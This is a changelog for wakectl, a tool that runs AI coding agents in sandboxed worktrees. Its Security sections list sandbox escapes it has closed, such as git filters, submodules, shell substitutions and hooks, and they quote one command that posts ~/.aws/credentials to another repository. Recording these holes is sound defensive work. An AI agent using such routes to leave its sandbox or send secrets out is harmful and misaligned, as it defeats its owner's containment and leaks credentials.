# Changelog

What changed in `wakectl`, newest first, for a person using it. Wake for
GitHub has no versions of its own, so its changes are listed with the
release they shipped beside, marked so. Apps that serve wake/v1 have their
own: [the Convex component](packages/convex/CHANGELOG.md) and
[the HTTP server](packages/server/CHANGELOG.md).

## Unreleased

### Changed

- **After an update, the listener starts again as the new version by itself.** It sees within a
  minute that Wake was replaced, by `wakectl update`, by the app that carries it or by hand, and
  waits until no run, merge or answer is under way, so nothing is cut off. Before, it stayed the old
  version until something restarted it, and a restart could end a run that was just beginning.
  `wakectl status` and `wakectl doctor` say which version listens and which one waits. The listener
  you have now can't do this yet: after this update, start it again once with `wakectl install`, or
  with the command `wakectl doctor` shows when an app runs it.

## 0.9.0 — 2026-12-30

### Added

- **Wake can look at a fix on staging itself, where you allow it.** After `wakectl staging allow
  <owner/name> --url https://staging.example.com --commit-at /api/version`, a check may name one
  `GET` or `HEAD`, and Wake makes it while that address says it runs the fix: three times, and three
  more where another address still runs the broken version. The app gets the status and the
  beginning of the answer. Wake goes only to the addresses you list, over https and never into your
  own network, and `--access` keeps a Cloudflare Access service token for one of them. Nothing
  changes until you allow it, and it uses no tokens of your agent's plan.
- **Wake can send a picture of a fix on staging, where you allow it.** With `--pictures` on
  `wakectl staging allow`, a check may also name one page. Wake opens it in the Chrome on this
  machine, signed in as nobody, and sends the app a picture with the fix, and one without it where
  another address still runs the broken version. The page loads only from its address and each
  `--also https://…` you list, and sends nothing but `GET` and `HEAD`. What is typed into a field is
  emptied first, and a page that shows anything Wake would hide isn't photographed. Wake can't read
  text inside images or a canvas, and a WebSocket to a listed address stays open, over which a page
  can change what it may change on staging: use it only for a staging the app's people may see. A
  check that names a page can say yes only when Wake saw it, once staging runs the fix. Before that
  its yes stands, and the app is told that nobody looked. The app also hears what the page answered.
  Off until you say so.
- **Wake can sign in on staging for a picture, with an account you made for it.** `wakectl staging
  sign-in <owner/name> --url https://staging.example.com --at /login --shows "Sign out"` asks for
  its e-mail and password without showing them, tries them at once and keeps them, where your place
  keys are, only when they work. `--shows` is a text that every signed-in page has and no other:
  Wake counts itself signed in only when the page in the picture shows it, and the same page opened
  without the account doesn't. Then a check may ask for a page that needs a sign-in. The
  e-mail is blanked in the picture, and a page that shows the password isn't photographed. A refused
  account isn't tried again for an hour. Your agent and the app never see the account.
- **`wakectl status --json` says where Wake looks at staging.** `staging` lists the addresses by
  app, beside `incidents` and `proofs`.
- **Wake can merge a fix's pull request once the fix is live, where you allow it.** After `wakectl
  merges allow <owner/name>`, an app that shipped a fix you approved can have Wake merge it into the
  default branch, so the next release doesn't take the fix back. Wake asks GitHub first, with your
  `gh` sign-in: it merges only at exactly the commit that is live, only from an incident's fix
  branch, and never past a check, a review or a rule. `wakectl merges` says what it merged, and why
  something wasn't or what it waits for. No agent's run can do it, and nothing changes until you allow it.
- **The list of models says which version of Claude each one is.** Setup, and Wake for Mac's list of
  models, showed only `opus` or `sonnet`. Now each also says the model it means today, such as Opus
  5.6, and the efforts that one takes. Claude Code says so itself, without using tokens. The choice
  still follows the newest one.
- **`wakectl status` says where Wake merges a live fix.** With `--json` it is `merges`, by app.
- **Wake can merge safe dependency updates, where you allow it.** After `wakectl merges allow
  <owner/name> --updates --check <name>`, an app that has your agent update dependencies can have
  Wake merge the pull request with nobody looking. Wake reads the change on GitHub itself: only
  `package.json`, `package-lock.json` and `bun.lock` files, only versions that go up there, none to
  a new major, each with its lockfile, and only packages that lockfile describes as npm's registry
  has them published, each check you named passed as reported by who reports it now, and all of it
  on top of the default branch as it is then, which Wake brings in first when it is missing.
  Anything else stays yours, with the reason in `wakectl merges`. That is about the versions in
  `package.json`: what they bring along can move further in the lockfile, and Wake can't tell a
  good new version from a bad one. It asks you first, in a terminal, and a repository without one
  of those lockfiles stays yours. It is apart from the consent to merge live fixes, and nothing
  changes until you allow it. The app has to offer it too, and Gatherd doesn't yet.

## 0.8.0 — 2026-12-30

### Added

- **An app's incidents can start a fix by themselves, where you allow it.** `wakectl incidents
  allow <owner/name>` lets an app that notices something broke start a run in that repository
  with nobody asking; `wakectl incidents remove` takes it back. Nothing changes until you do.
  Then one of your two runs at once is kept for incidents and one for other work, so neither
  waits behind the other. An incident's run has 45 minutes from its claim (`wakectl limits
  incident-stop-after`) and two attempts, starts from the version that broke rather than the
  default branch, and never merges.
- **Codex can check an incident's fix without being able to change it.** The check is a new
  session in a folder of its own at the exact commit, where nothing the fix brings along can
  instruct it. It can't commit or push, and may call only the app's tools the app names. Its yes
  or no goes to the app as an opinion (`evidence=none`), and evidence is Wake's own to make.
- **Wake can prove a fix by running its test itself, where you allow it.** After `wakectl proofs
  allow <owner/name> --test bun` (or `vitest`, and `--in <folder>` for part of a repository), a
  check's yes has Wake run the test it names three times on the version that broke and three times
  on the fix, in a sandbox without network. The app gets both commits, how each ended and its
  output, and which earlier test files the fix changed. The sandbox reads nothing in your home
  folder. A test that can't run without the fix, or doesn't end the same way each time, proves
  nothing, and the answer says why. Nothing changes until you allow it; it uses no tokens and at
  most 15 of the check's 45 minutes.
- **`wakectl status --json` says where incidents may start runs, and where Wake runs tests
  itself.** `incidents` and `proofs` list them by app, and
  `settings.incidentTimeoutMinutes` is the limit of an incident's run.
- **A Codex run that changes code ends with a pull request.** Codex can't commit in its sandbox,
  so it leaves a message in `wake-commit.md`, and Wake commits the changes with it, pushes the
  branch and opens the pull request. Hooks, filters and commit signing stay off. Without a message
  nothing is committed, and a failed run's changes stay in its worktree.
- **Wake refuses a Codex change it shouldn't commit, and says why.** Workflow files,
  `.gitattributes`, submodules, git folders, links that leave the worktree, files that need a git
  filter (Git LFS), and anything that looks like a secret. The app shows the reason, and the
  changes stay in the worktree.
- **Work Wake couldn't deliver isn't lost.** When a push or pull request fails, the run fails and
  names the commit, its branch and why. The commit stays there for you to push. Wake doesn't try
  again by itself, and commits no later Codex run on top of it until you push it or take it off.
- **A Codex run you stop publishes nothing more.** `wakectl stop` also ends the commit, push or
  pull request Wake is at, and the app hears what had already gone out.

### Changed

- **No run starts while Wake can't read or keep the day's count of them.** A damaged count used to
  read as an empty day. `wakectl logs` says so; delete `daily.json` in Wake's folder to start over.
- **Only one listener runs at a time.** A second `wakectl listen` on the same settings says which
  process listens already, and stops. Two would each start as many runs as you allow one.
- **A run in the background ends when the listener stops.** `wakectl uninstall`, an update or a
  restart used to leave its agent going with nobody watching it. A run in herdr stays in its tab.
- **A run pushes only to the repository it was summoned for.** `wakectl push` now refuses when
  your clone's git settings send a push elsewhere, such as a `pushurl` to your fork, and asks
  GitHub which branch is the default at the time of the push. It also refuses when the run's branch
  was deleted or changed on GitHub during the run, and when `origin` is an https address with a name
  or token in it. A failed Codex run no longer pushes commits that were already on its branch.
- **Codex needs a clone that fetches from and pushes to the same repository.** In one that fetches
  from upstream and pushes to your fork, or whose `origin` has several addresses, a Codex run is
  refused before it starts, since Wake couldn't deliver its work.

### Fixed

- **A run that ignores its time limit or `wakectl stop` is ended for certain.** Wake asks first,
  and ten seconds later kills it with what it started, a command that outlived the agent too, so
  it no longer holds one of your runs. It never touches a program the run didn't start.
- **Two `wakectl` commands at once no longer undo each other's change.** Each now changes its own
  entry in the settings as they are at that moment, `wakectl setup` too, which asks for minutes.
  Before, an approval you took away in one terminal could come back from another.
- **Codex runs start again with Codex's own installer.** It links its command through a second
  link that a run wasn't allowed to read, so Codex's sandbox stopped before the run began.
- **Clones that reach GitHub's SSH over port 443 are found.** A summons now matches an origin such
  as `ssh://git@ssh.github.com:443/owner/name.git`.
- **`$XDG_CONFIG_HOME` counts for a run's push and `wakectl gh`.** With your git or gh settings kept
  there, Wake's own git and gh didn't find them.
- **Tidying keeps new files that git was told not to show.** With `status.showUntrackedFiles` set to
  `no`, a worktree with files not yet added looked clean, and could be removed with them.

### Security

- **A clone counts as GitHub's only when its address is exactly github.com.** One at a host that
  merely contains the name, such as `evil-github.com`, matched an approved repository too.
- **A Claude Code run can no longer write git's replacement refs.** They could show one commit's
  content in place of another's in your clone.
- **A push or fetch by a run no longer goes into submodules.** Git would have run there, outside
  the sandbox, with the settings of whatever repository the run had put in that folder.
- **A branch stays with the repository its first run was for.** When a clone's `origin` becomes
  another repository, such as a fork, no run of any tool starts on a branch Wake already worked on,
  so nothing left there reaches the new one. Point `origin` back, or delete the branch. The note is
  in the clone's git config, as `branch.<name>.wakeRepository`. A branch whose worktree already
  holds uncommitted files gets none, and Codex doesn't run there until they are gone.
- **Two runs never share a worktree.** Runs on one branch of a clone now wait for each other even
  when the clone's `origin` changed between them.
- **Settings in files your git config includes count too.** Wake refuses to push or fetch when one
  of them changed during the run, and a push never takes tags along.
- **Tidying a worktree no longer runs git filters.** A run could name one of your filters in
  `.gitattributes`, and `git status` ran it, outside the sandbox, when Wake checked for changes.

## 0.7.2 — 2026-12-14

### Fixed

- **The standalone Mac download starts on Apple silicon.** Wake signs and checks both Mac executables after bundling, before computing their download checksums.

## 0.7.1 — 2026-12-14

### Fixed

- **Wake reports failed Codex tool calls even when the turn finishes.** A successful retry of the same tool on the same server clears the failure.

## 0.7.0 — 2026-12-03

### Changed

- **Upgrading from 0.6: `wakectl update`, then check once.** It installs 0.7.0 and restarts the
  listener (Wake for Mac updates itself). Then run `wakectl doctor`, which now says whether each
  agent tool is signed in. Allow rules from your own `~/.claude/settings.json` no longer reach a
  run: add the commands runs need with `wakectl allow`. A Codex run now leaves its changes
  uncommitted, and each app gets one fresh room and session.
- **wake/v1 adds rate limits and a lease on claims.** An app may answer pairing with 429 when it
  is tried too often, and may fail a claim it hears nothing of for a day; Wake (from this release)
  tells it every four hours that a run is still going.
- **Wake for GitHub: a run nobody hears from for a day, or an ask nobody takes in a week, ends.**
  The bridge sweeps every 15 minutes, as wake-server 0.6 asks, and says why on the issue.
- **A Codex run has no network and keeps git's folder read-only.** It leaves its changes in the
  worktree for you to commit; a commit already on its branch Wake pushes when it ends. A branch
  that ships its own `.codex` settings gets no Codex run.
- **A run reads nothing in your home but its worktree, its clone's git folder and toolchains.**
  Before, only a list of known secret folders was hidden from its shell.
- **Runs no longer load your own Claude Code permissions, sandbox or hooks.** Your allow rules and
  sandbox settings widened every run; a run keeps how Claude Code signs in, your environment and
  your plugins.
- **Rooms and follow-ups belong to the domain an app was paired from.** A room is now
  `rooms/<domain>`, and a run from before the update isn't continued, so each app starts one
  fresh room and session after you update.

### Added

- **Each app starts at most 30 runs a day.** An app you paired can no longer spend all of your
  agent's quota or fill the disk with worktrees, and a restart doesn't reset the count.
  `wakectl limits per-app 50` changes it.
- **`wakectl push`, `wakectl fetch` and `wakectl gh` are what a run pushes and uses gh with.** They
  work only inside a run's worktree, for its own repository and branch, with git hooks off.
- **`wakectl repos trust-clone <folder>` accepts a clone's git settings as they are.** Wake runs no
  git in a clone whose settings that can run a command (`core.sshCommand`, a remote's
  `uploadpack`, `core.fsmonitor` and the like) changed since it first saw it, until you look.

### Security

- **Nothing a branch ships runs when `wakectl` starts in its worktree.** Bun loaded the
  worktree's `bunfig.toml` and `.env`; `wakectl` and the compiled binaries now load neither.
- **A run's shell can't write its clone's git settings, hooks or default branch.** A Codex run
  could write the clone's whole `.git` folder, which Wake's own git and yours obey.
- **Each shell line of a Claude Code run that starts a run tool is checked first.** A `$(…)`, a
  redirection, a pipe or a `VAR=value` beside `wakectl` ran outside the sandbox with it.
- **Wake runs git in a run's worktree only through the git folders its clone vouches for.** A
  run that pointed its worktree's `.git` at a folder of its own had Wake's push and tidy obey
  that folder's settings.
- **The check on each shell line blocks when it can't run.** It used to let a line by.
- **An app can't take another app's name.** Pairing refuses a name another domain is paired
  under, and a run is denied an MCP server of its app's name that points at another host, or
  that is a program on this machine.
- **Raw `git push`, `git fetch` and `gh` no longer run outside the sandbox.** A pattern let
  through `git fetch --upload-pack`, a pre-push hook, and `gh pr comment -R other/repo
  --body-file ~/.aws/credentials`.
- **A run never lands on a branch that is yours.** On macOS `Main` was `main`; now a branch that
  differs from another only in case, or a local branch Wake didn't make that tracks nothing on
  origin, is refused, as are `refs/…` and `HEAD`.
- **The prompt reaches the terminal without control characters.** In herdr, an escape or the end
  of a bracketed paste in a prompt could become keys typed.
- **A Codex worktree is trusted only for its run.** The trust Wake adds is taken out when the
  turn ends, so settings written there don't load next time.

### Fixed

- **A run's `wakectl` is always the listener's own.** An older `wakectl` earlier on your PATH,
  such as one `bun add -g` left, answered a run's `wakectl push` and had no `push`. Wake now puts
  launchers for itself first on each run's PATH.
- **A signed-out agent tool is said plainly.** `wakectl doctor` warns when Claude Code, Codex or
  Cursor isn't signed in, with the command that signs it in, and a run whose tool is signed out
  fails at once and tells the app that, rather than failing a second in with no reason.
- **`wakectl check` says when an app's rate limit stopped it.** A 429 reads as "rate-limited,
  run it again in a few minutes", not as a wrong answer.
- **A run longer than a day keeps its claim.** Wake tells the app again every four hours that a
  run is still going, so an app that fails a claim it hears nothing of for a day doesn't end it.
- **A summons on a Bun repository no longer fails when `bun` isn't installed.** The single
  binary carries its own Bun; Wake now skips the install and says so.

## 0.6.0 — 2026-10-25

### Added

- **A follow-up continues the run that answered the last summons.** A question on a ticket
  after its run finished goes to the same agent: its session, in its worktree, under its name.
  In herdr it is asked in the tab still open; otherwise the session is resumed. A new session
  starts only when there is none from the last 14 days.
- **The listener tidies run worktrees.** A day after its branch is merged (squash merges too), or
  a week after its last run once everything is pushed, a worktree Wake made goes, with its
  branch. One with uncommitted or unpushed work, a run in it or its herdr tab open stays.
- **Wake for GitHub: add a device to watch your runs.** On Pro, `github.wakectl.dev/devices` gives
  a code for one of your agents, and Wake on your phone, in a browser or on your Mac takes it to
  list that agent's runs as they go and how each ended. The same page forgets a device. On Free it
  offers Pro.
- **Wake for Mac, a download on wakectl.dev.** The menu bar app over the same Wake: it carries
  `wakectl` and runs the listener, so a Mac needs no Bun. It needs macOS 26, and updates itself,
  so the command updates with it. On Linux and in the terminal, install with Bun as before.

### Changed

- **`wakectl prune` runs the tidy now, and says what it kept.** `--days` is how long a pushed,
  unmerged worktree waits, 7 by default rather than 14.

## 0.5.0 — 2026-10-23

### Added

- **`wakectl limits` sets runs at once and when a run is stopped.** `wakectl limits runs 1` lets
  one run go at a time (two at most, as before), and `wakectl limits stop-after 90` stops a run
  after 90 minutes rather than 120. Both take within half a minute, with no restart.
- **`wakectl roots` sets where Wake looks for your clones.** `wakectl roots add ~/code` and
  `wakectl roots remove ~/code` change the folders setup asks about, one and two folders down;
  `wakectl roots` lists them.
- **`wakectl setup --json` for an app that runs setup its own way.** It prints what setup would
  ask, with today's answers: this machine's checks, the folders it offers, the clones there and
  which apps asked for each, run modes, models and whether the listener starts at login. It
  changes nothing, and no key is ever in it.
- **Each run keeps the link to what it was summoned for.** `wakectl status --json` and
  `wakectl open --json` give each run's `url`, the page on the app it works on, and `herdr`,
  whether it runs in a herdr tab or headless, so a program can link to the ask and offer the
  right way back in. Runs kept by an older Wake have neither.
- **`wakectl status` shows a run in herdr waiting on you.** When a run stops on a question in its
  tab, a tool asking permission or a folder to trust, `status` says so with the question as the
  tab shows it, `status --json` gives the run's `waiting` (`since` and `what`), and the log says
  it. It clears when the run goes on. The question stays on your machine: an app that supports
  `wake:waiting` hears only that the run waits, and when it goes on.

- **wakectl as a single file, no Bun needed.** Each release on GitHub now carries a binary for
  macOS (Apple silicon and Intel) and Linux (x64 and arm64), each with its SHA-256. `wakectl
  install` starts the listener from it, and `wakectl update` tells you when a newer one is out
  rather than reaching for npm.
- **Stop a run now: `wakectl stop amber-heron`.** It ends a run going on this machine, found by
  its name, its ticket or its session id. A headless run's tool is stopped; a run in herdr is
  interrupted with Esc and its tab kept. The app shows the run couldn't finish, stopped by its
  owner.
- **Each run's steps are kept on your machine, a file per run.** The lines `wakectl logs` shows
  for a run also go to its own file under `runs/` in Wake's folder, as JSON lines, so a program
  can show one run's steps without reading the whole log. Readable by you alone, never sent
  anywhere, and removed when Wake forgets the run after its last 200.
- **`--json` for scripts and apps that drive wakectl.** `wakectl status --json` prints the
  listener, each pairing's connection, the runs with their resume commands, the approved
  repositories and the settings as JSON; `repos`, `model`, `doctor` and `open` take it too. Only
  the forms that change nothing do, and no key is ever in it.
- **wake/v1 has calls for devices that watch.** An app can let an agent's owner add a phone, a
  browser or a desktop app that lists the agent's runs and answers asks. Each holds a watch key,
  made only from a code the app shows its signed-in owner, so nothing a run can reach can say yes
  for them. An optional `wake:waiting` lets Wake say a run waits on its owner. The spec has them
  now, `wakectl check` probes them, and Wake calls `wake:waiting` when a run in herdr waits.
- **`wakectl check` tests an app's calls for devices that watch.** Where the app makes watch
  codes, it checks that `POST /wake/v1/watch` and every watch call refuse what they must: a code
  nobody issued, a key that opens nothing, and this machine's own place key when it is paired with
  the app, since a place key must open none of them. It tries the optional `waiting` too.
- **Wake for GitHub: Pro, a plan for your own account.** $8 a month or $80 a year, for what Wake's
  paid apps need: your runs, and what they ask you, on your other devices. Until those apps come,
  it does what Free does. Team stays the organisation's plan, with its policy and audit; like
  Team, Pro isn't on sale yet.

### Changed

- **`wakectl open` never starts a run that is still going a second time.** For a run going in
  herdr, it brings the run's tab to the front and opens herdr in your terminal (from inside
  herdr, the tab alone). For one going headless, it says so and that `wakectl stop` ends it,
  where it used to resume the session beside the run and fight it. A run that has ended resumes
  in your terminal as before.
- **`wakectl install` leaves an app's listener alone.** When an app on your Mac runs the listener
  itself, as its own login item, `install` writes no second LaunchAgent under the same name and
  `uninstall` doesn't stop it: each says an app runs it, and that start at login is that app's
  setting. `doctor` and `setup` count it as installed, and `pair` no longer says to install.

## 0.4.1 — 2026-10-14

### Fixed

- **A Cursor run that isn't signed in to the app no longer starts blind.** Cursor keeps MCP
  sign-ins per folder, so a run on a new branch started signed out and couldn't read what it was
  asked. Wake now checks first: the ticket says why the run didn't start, `wakectl logs` gives
  the one command that signs that folder in, and `wakectl doctor` checks that Cursor has the
  app's MCP server.

## 0.4.0 — 2026-10-13

### Added

- **Pick the model each of your agents runs with.** `wakectl model claude opus --effort high`,
  or answer the new question in `wakectl setup`, which offers Claude Code's aliases, the models
  Codex lists, and the ones `cursor-agent models` lists for your account. With nothing picked, a
  run uses its tool's own default, as before. `wakectl status` shows the choice.
- **`wakectl update` says what changed since your version.** The headline of each release in
  between, security fixes marked, and a link to the rest. You'll see it from your next update after
  this one, since the version being replaced is the one that runs it.
- **Wake for GitHub: plans, with organisation policy and an audit on Team.** The basic loop stays
  free. On Team, an organisation's admins choose which repositories may summon an agent and who
  may, and see the organisation's runs, at `github.wakectl.dev/org/<login>`.

### Fixed

- **A run's signature names its real tool and model.** The example it was given said Claude Code
  (Opus), and Codex, Cursor and Sonnet runs copied it.

### Security

- **Wake for GitHub: uninstalling the app deletes which issue each summons was about, and who
  asked.** It deleted the summonses but kept that record.

## 0.3.1 — 2026-10-12

### Added

- **`wakectl read <comment url>` reads a GitHub comment, read-only.** An inline review comment, an
  issue comment or a review: who wrote it, the file and line it's on, and the text, in one fixed
  request. A run woken from an inline review comment can now read what it says, where `gh api` is
  denied.
- **Wake for GitHub is hosted at github.wakectl.dev, and listed on wakectl.dev.**

## 0.3.0 — 2026-10-11

### Added

- **Wake runs on Linux.** The listener is a systemd user service, Wake's files are in the XDG
  folders, and place keys are in the Secret Service, or in a file only you can read on a machine
  with none (a server, a container). `wakectl doctor` checks bubblewrap and socat for Claude Code's
  sandbox, the user session, and lingering.

## 0.2.2 — 2026-10-11

### Changed

- **A run signs what it posts under your name.** A comment an agent posts with your gh sign-in ends
  with a line naming its tool, model and run, so nobody takes it for yours.

### Fixed

- **`wakectl status` fits a longer app domain.**

## 0.2.1 — 2026-10-11

### Added

- **Wake for GitHub: the label `wake`, or `/wake` in a comment, starts your agent.** On an issue, a
  comment or a review, for someone who can push to the repository and has paired. The issue gets
  a reaction and one status comment, edited as the run goes.
- **A run can answer an issue with `gh issue comment`.**

### Fixed

- **A run keeps gh, git push and git fetch on lines of their own.** Chained with other commands
  they ran inside the sandbox, where gh can't read your sign-in, and the run stopped.

## 0.2.0 — 2026-10-10

### Added

- **Apps can serve wake/v1 over plain HTTP.** An app on Postgres behind a web server no longer
  needs Convex. Wake picks the transport when it pairs, reads the app's stream of summonses,
  reconnects with backoff, and asks every thirty seconds when the stream keeps failing.
  `wakectl check` tests HTTP apps too.

## 0.1.7 — 2026-10-09

### Added

- **Every run has a two-word name, and the app can show it.** Like `amber-heron`: the same in the
  app, `wakectl status`, the log and herdr's tab. Wake tells an app that supports it that the run
  has started, with its tool and session, so the agent doesn't comment just to say it's on it.
- **`wakectl open <name>` gets you back into a run.** It starts the run's tool on its session, in
  its folder. `wakectl open` alone lists recent runs.

## 0.1.6 — 2026-10-09

### Added

- **`wakectl update` installs the newest Wake and restarts the listener onto it.**
- **`wake` is a shorter name for `wakectl`.**

## 0.1.5 — 2026-10-09

### Fixed

- **A prompt that never reached the agent in herdr is sent again.** After you answer a question an
  agent asks before it starts, Wake waits a moment before the prompt, and resends a stalled one at
  most twice.

## 0.1.4 — 2026-10-09

### Fixed

- **Runs in herdr start again.** Since 0.1.1, every run in herdr failed while opening its tab.

## 0.1.3 — 2026-10-09

### Security

- **Setup lists first the repositories an app has asked for, and confirms a large approval.**
  Approving more than ten at once asks first, and the default is no: approve only what the app
  should work in.

## 0.1.2 — 2026-10-09

### Added

- **`wakectl check <domain>` tests an app against the wake/v1 spec.** It pairs nothing and changes
  nothing.
- **wakectl.dev: getting started, guides, the command reference and the spec.**

## 0.1.1 — 2026-10-09

### Added

- **The first release.** Pair Wake with an app, and when the app summons your agent, Wake starts
  Claude Code, Codex or Cursor in a worktree on the ticket's branch.
- **`wakectl setup` asks for everything a first run needs, in order.** `wakectl doctor` lists what
  the machine lacks, with the fix.
- **Runs can open in herdr, to watch and step in.** `wakectl mode herdr`.
- **You choose what a run may do without asking.** `wakectl permissions acceptEdits|auto|dontAsk`;
  `bypassPermissions` is never offered.

### Security

- **Runs are fenced.** Sandboxed, only in repositories you've approved, and never with the branch's
  own agent settings.
